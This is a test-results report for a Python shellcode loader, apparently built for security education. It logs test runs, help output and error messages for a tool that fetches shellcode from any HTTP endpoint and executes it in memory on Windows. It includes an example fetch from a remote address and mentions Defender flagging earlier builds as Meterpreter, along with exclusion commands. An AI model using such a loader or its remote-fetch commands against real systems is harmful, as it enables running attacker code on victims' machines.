# Test results

Every result below comes from the command named next to it, run on the day that is stated. "Not verified" means exactly that: nobody has run it. Nothing is marked as passed unless it was run.

## 2026-12-17: the Python loader with the endpoint inside

### Environment

| Item | Value |
| --- | --- |
| Linux | Kali Work-VM, kernel `7.2.15+kali-amd64`, x86_64 |
| Python | 3.14.10. The code needs Python 3.10 or later; no other version was tried |
| requests | 2.34.2 |
| pytest | 9.1.1 |
| Windows | Nothing was run on Windows |

### The automated tests

Command, run in the project folder: `python3 -m pytest -q`

Result: **41 passed, 1 skipped in 8.86 s** (42 tests). The skipped test is `test_run_executes_bytes_in_memory_on_windows`: it needs Windows. What each test checks is in [test-matrix.md](test-matrix.md).

| File | Tests | Result |
| --- | --- | --- |
| `tests/test_loader.py` | 31 | 30 passed, 1 skipped |
| `tests/test_identity.py` | 4 | Passed |
| `tests/test_make_release.py` | 4 | Passed |
| `tests/test_build_exe.py` | 3 | Passed |
| All | 42 | 41 passed, 1 skipped |

What the suite shows, all on Linux:

- **The endpoint inside the loader and the fetch, which the teacher's addition is about.** The demo payload in `loader.py` is the approved one: 296 bytes with the SHA-256 `8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2`. The loader fetches it from the endpoint of `loader.py` and gets the same bytes; the endpoint logged `python-requests/`, so the request came from `requests`. The endpoint answers JSON, 404 elsewhere, and logs every request with the User-Agent. Eight answers without a payload and three addresses are refused with their own line.
- **The address and the endpoint inside the program.** The address is the argument, or the first line of `endpoint.txt` (with Notepad's mark and Windows line ends), and falls back to the endpoint inside the program when there is no `endpoint.txt`. An empty file is reported. `endpoint.txt` is looked up next to the exe file when the loader is built (`sys.frozen` is set in the test). `start_endpoint()` serves a payload on a free port and gives up when the address is taken.
- **`main()`.** With nothing it serves and fetches on its own and prints the five lines in their order. With `--payload` it serves that file and fetches it. With an address it asks that one and not the endpoint inside. A payload file that cannot be read gives its line. The script runs from any folder and prints its lines.
- **Bytes that run in memory.** Always the six harmless bytes `mov eax, 42; ret`. On Windows four tests run them: `test_run_executes_bytes_in_memory_on_windows`, `test_main_serves_a_payload_of_ones_own`, `test_main_asks_the_address_it_is_given` and `test_the_script_runs_from_any_folder`. None of the four has run: no Windows here, and on Linux `run()` stops before the memory steps. The demo payload is never run by a test: it is fetched over HTTP on the loopback address and compared as bytes.
- **The rest.** The banner is the approved art, one line in a narrow terminal, coloured only in a terminal that allows it. The package holds the program and its checksums, and names the program that is missing. The build script shows the end of PyInstaller's output when it fails and refuses other systems than 64-bit Windows.

### The runs by hand on Linux

| Command | Output | Exit code |
| --- | --- | --- |
| `python3 loader.py`, with no argument and no `endpoint.txt` beside it, run twice in a row | The banner, then the five lines below, in both runs | 1 |
| `python3 loader.py http://127.0.0.1:9/payload`, where nothing listens | The banner, then the three lines below | 1 |
| `python3 loader.py --payload finns-inte.bin` | The banner, then `[FAIL ] The payload file can not be read: finns-inte.bin` | 1 |
| `python3 loader.py --version` | `loader.py 0.2.0`. In the built program the name is expected to be `Kalkylator.exe 0.2.0`, because argparse takes the name of the program: not observed | 0 |
| `python3 loader.py --help` | The help menu below | 0 |
| `python3 build_exe.py` | `[FAIL ] Run this on 64-bit Windows: PyInstaller builds only for the system it runs on.` | 1 |
| `python3 make_release.py`, without the program in `windows/` | `[FAIL ] Missing in windows: Kalkylator.exe. Build the program on 64-bit Windows first: python build_exe.py` | 1 |

The banner is printed at every start: 13 lines of art, with no empty line after them, so the next line comes directly after `v0.2.0 | (c) 2026 ...`. In a terminal on Linux the rose is dark green, LOADER and the version turquoise, NORTHDETECT white and the tagline grey-blue. Colours were not seen on Windows.

With no argument and no `endpoint.txt`, both runs:

```
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:8000/payload
[INFO ] 127.0.0.1 GET /payload 200 python-requests/2.34.2
[ OK  ] Payload from the endpoint: 296 bytes
[FAIL ] The loader runs on 64-bit Windows only.
```

The five lines in their order: the endpoint's line, the request, the endpoint's line for the request, the payload, and on Linux the refusal of `run()`. On Windows the last line is expected to be (not observed):

```
[ OK  ] The payload thread has ended with code 0
```

and Calculator open. The exit code of the thread is whatever the shellcode leaves; `0` is not promised.

With an address where nothing listens:

```
[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes
[INFO ] GET http://127.0.0.1:9/payload
[FAIL ] No endpoint answers at http://127.0.0.1:9/payload
```

`python3 loader.py --help` at 80 characters:

```
usage: loader.py [-h] [--payload PAYLOAD] [--version] [address]

       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors

NorthDetect Loader is a loader for education, security research and lab
testing with written permission. It serves the demo payload on an endpoint
inside the program, fetches it from there with the library requests, or from
any endpoint whose address is given, and runs the bytes in its own memory on
64-bit Windows. The demo payload opens Calculator and nothing else.

positional arguments:
  address            any http:// or https:// address that answers with JSON;
                     without it, the first line of endpoint.txt next to the
                     program, else the endpoint inside the program

options:
  -h, --help         show this help message and exit
  --payload PAYLOAD  raw shellcode in a .bin file that the endpoint inside the
                     program serves, for an isolated lab only. Without it the
                     demo payload is served
  --version          show program's version number and exit

examples:
  python loader.py  # the endpoint inside the program, else endpoint.txt
  python loader.py http://10.0.0.5:8000/payload  # any endpoint with JSON
```

### The request as the endpoint received it

Observed on 2026-12-16 with requests 2.34.2, and unchanged on 2026-12-17:

```
Host: 127.0.0.1:45965
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate, br, zstd
Accept: */*
Connection: keep-alive
```

One `GET`. No body, no cookie, no name, nothing of the computer. `requests` reads the proxy settings of the environment (`HTTP_PROXY`, `HTTPS_PROXY`, `NO_PROXY`); nothing was tested with a proxy.

The answer: status 200, `Content-Type: application/json; charset=utf-8`:

```
{"payload": "<the 296 bytes of the demo payload in base64>"}
```

### The failure lines

All observed on Linux. `[INFO ]` goes to standard output, `[FAIL ]` to the error output.

| Situation | Lines | Exit code |
| --- | --- | --- |
| Address without `http://` or `https://` | the line of the endpoint, then `[INFO ] GET <address>`, then `[FAIL ] Not a valid http:// or https:// address: <address>` | 1 |
| Nothing listens at the address given | the line of the endpoint, `[INFO ] GET <address>`, then `[FAIL ] No endpoint answers at <address>` | 1 |
| Other path on an endpoint | `[FAIL ] The endpoint answers with status 404, not 200` (any other status than 200 is named) | 1 |
| Answer that is not JSON | `[FAIL ] The answer is not JSON` | 1 |
| JSON without the field `payload` as text | `[FAIL ] The JSON has no field "payload" with text` | 1 |
| Field is not base64 | `[FAIL ] The field "payload" is not base64` | 1 |
| Field is empty | `[FAIL ] The field "payload" is empty` | 1 |
| `endpoint.txt` exists but is empty | `[FAIL ] endpoint.txt is empty: write the address on one line` | 1 |
| Certificate that the computer does not trust | `[FAIL ] The certificate of <address> is not trusted by this computer` | 1 |
| Other error from `requests` | `[FAIL ] requests could not get <address>: <the text of requests>` | 1 |
| `--payload` names a file that cannot be read | `[FAIL ] The payload file can not be read: <path>` | 1 |

There is no failure for "no argument and no `endpoint.txt`": that is the normal case, and the endpoint inside the program is asked.

### Not verified

- **`run()` on Windows**: the five memory steps through `ctypes` have never executed anywhere. That the loader opens Calculator is therefore not verified.
- **`Kalkylator.exe`**: not built. PyInstaller has not run. Its size, its start time and its behaviour are unknown. The lookup of `endpoint.txt` next to a real exe file has therefore never run either.
- **Defender**: not tested on the Python loader or on the exe file, which holds the demo payload as hex text. The only Defender observation of the project is from the C programs: `Trojan:Win64/Meterpreter.E`, on 2026-12-06 on `loader.exe` and the release of 0.1.0. That says nothing about the Python loader. The exclusion commands of the project's instructions were not re-verified.
- Colours of the banner in Windows Terminal, PowerShell and cmd: not seen.
- `https`, an endpoint on another machine, and a proxy: not tested.
- When another program already listens on `127.0.0.1:8000`, the loader asks whatever answers there. That is by the code: the refusal of `start_endpoint()` is tested, the fetch from another program there is not.
- The suite on Windows: `39 passed, 3 skipped` is expected there, because three tests skip themselves on Windows. Expected, not measured.
- The Windows version: the exe file is expected to need Windows 10 or later, because Python 3.14 needs it. Expected, not tested.
- `.github/workflows/tests.yml`: not run. It runs when the owner pushes.

The manual tests that remain are in the [Windows checklist](test-matrix.md#windows-checklist) of test-matrix.md.

## History: the C programs

The results of the C programs of 2026-12-06 to 2026-12-16 are in the git history: `docs/test-results.md` at commit `830290c`. Two facts of them still matter:

- **2026-12-15, the owner's test.** The owner started the two C demonstration programs on a Windows machine, and both opened Calculator. The demo payload is the same 296 bytes as today, so the payload works on Windows, and the five memory steps work in C. The `ctypes` calls of the Python loader are the same five calls with the same constants. That is an argument, not a test of `run()`.
- **2026-12-06, Defender.** Defender found `Trojan:Win64/Meterpreter.E` on `loader.exe` and the release of 0.1.0, both C programs. That says nothing about the Python loader.
